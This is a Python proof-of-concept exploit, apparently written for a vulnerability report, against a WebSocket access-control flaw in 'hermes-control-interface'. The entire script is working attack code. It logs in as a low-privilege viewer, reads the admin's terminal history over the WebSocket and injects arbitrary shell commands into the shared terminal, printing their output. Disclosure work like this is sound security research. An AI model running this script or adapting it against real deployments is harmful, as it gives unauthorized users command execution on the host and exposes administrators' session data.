#!/usr/bin/env python3
"""
hermes-control-interface — WebSocket RBAC Bypass PoC
CVE: Pending
Reporter: Mateus Gama (theblessone.sec@gmail.com)

Usage: python3 ws_rbac_bypass.py <base_url> <username> <password> [command]
Example: python3 ws_rbac_bypass.py http://localhost:3000 viewer viewer123 "id && whoami"
"""

import asyncio
import json
import sys
import requests
import websockets


def login(base: str, username: str, password: str):
    s = requests.Session()
    r = s.post(f"{base}/api/auth/login",
               json={"username": username, "password": password})
    r.raise_for_status()
    data = r.json()
    print(f"[+] Logged in as: {data['user']['username']} (role: {data['user']['role']})")
    return s.cookies.get_dict(), data.get("csrfToken", "")


async def exploit(base: str, cookies: dict, command: str):
    ws_url = base.replace("http", "ws") + "/ws"
    cookie_hdr = "; ".join(f"{k}={v}" for k, v in cookies.items())

    async with websockets.connect(ws_url, extra_headers={"Cookie": cookie_hdr}) as ws:
        snapshot = json.loads(await ws.recv())
        print(f"[+] WebSocket connected (type: {snapshot['type']})")

        # Receive terminal history (admin session data)
        try:
            msg = json.loads(await asyncio.wait_for(ws.recv(), timeout=1.5))
            if msg.get("type") == "terminal-transcript":
                buf = msg.get("buffer", "")
                print(f"[+] Terminal history received ({len(buf)} chars — admin session hijacked)")
        except asyncio.TimeoutError:
            pass

        # Inject command into shared PTY
        await ws.send(json.dumps({"type": "terminal-input", "data": command + "\n"}))
        print(f"[+] Injected: {command!r}")
        print("[+] Output:")

        for _ in range(8):
            try:
                msg = json.loads(await asyncio.wait_for(ws.recv(), timeout=2))
                if msg.get("type") == "terminal-output":
                    print("   ", msg.get("data", "").strip())
            except asyncio.TimeoutError:
                break


if __name__ == "__main__":
    if len(sys.argv) < 4:
        print(f"Usage: {sys.argv[0]} <base_url> <username> <password> [command]")
        sys.exit(1)

    base = sys.argv[1].rstrip("/")
    username = sys.argv[2]
    password = sys.argv[3]
    command = sys.argv[4] if len(sys.argv) > 4 else "id && whoami && hostname"

    cookies, _ = login(base, username, password)
    asyncio.run(exploit(base, cookies, command))
